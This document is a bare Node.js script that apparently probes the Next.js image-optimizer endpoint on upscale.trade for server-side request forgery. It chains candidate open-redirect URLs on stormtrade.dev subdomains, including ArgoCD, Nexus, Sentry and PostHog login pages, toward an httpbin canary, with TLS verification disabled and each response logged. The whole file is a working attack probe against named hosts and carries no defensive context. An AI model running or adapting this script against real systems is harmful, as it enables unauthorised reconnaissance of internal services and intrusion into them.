const https=require('https');
const enc=encodeURIComponent;
const opts=[
 'https://landing.stormtrade.dev//httpbin.org/status/418',
 'https://landing.stormtrade.dev/redirect?url='+enc('https://httpbin.org/status/418'),
 'https://landing.stormtrade.dev/?next='+enc('https://httpbin.org/status/418'),
 'https://landing.stormtrade.dev/login?redirect='+enc('https://httpbin.org/status/418'),
 'https://nexus.stormtrade.dev/login?redirect='+enc('https://httpbin.org/status/418'),
 'https://argocd.k8s.stormtrade.dev/login?redirect='+enc('https://httpbin.org/status/418'),
 'https://sentry.stormtrade.dev/auth/login/?next='+enc('https://httpbin.org/status/418'),
 'https://posthog.stormtrade.dev/login?next='+enc('https://httpbin.org/status/418')
];
function req(host,path){return new Promise(res=>{const o={hostname:host,port:443,path:path,method:'GET',headers:{'user-agent':'Mozilla/5.0','accept':'*/*'},rejectUnauthorized:false,timeout:20000};const r=https.request(o,x=>{let b='';x.on('data',d=>b+=d);x.on('end',()=>res({s:x.statusCode,len:b.length,b:b.slice(0,70)}));});r.on('error',e=>res({s:'ERR',len:0,b:String(e).slice(0,60)}));r.on('timeout',()=>{r.destroy();res({s:'TO',len:0,b:''})});r.end();});}
(async()=>{
 for(const u of opts){const p='/_next/image;.png?url='+enc(u)+'&w=64&q=75';const r=await req('upscale.trade',p);console.log('OPTI',u,'S',r.s,'LEN',r.len,'B',r.b.replace(/\n/g,' '));await new Promise(z=>setTimeout(z,2500));}
})();
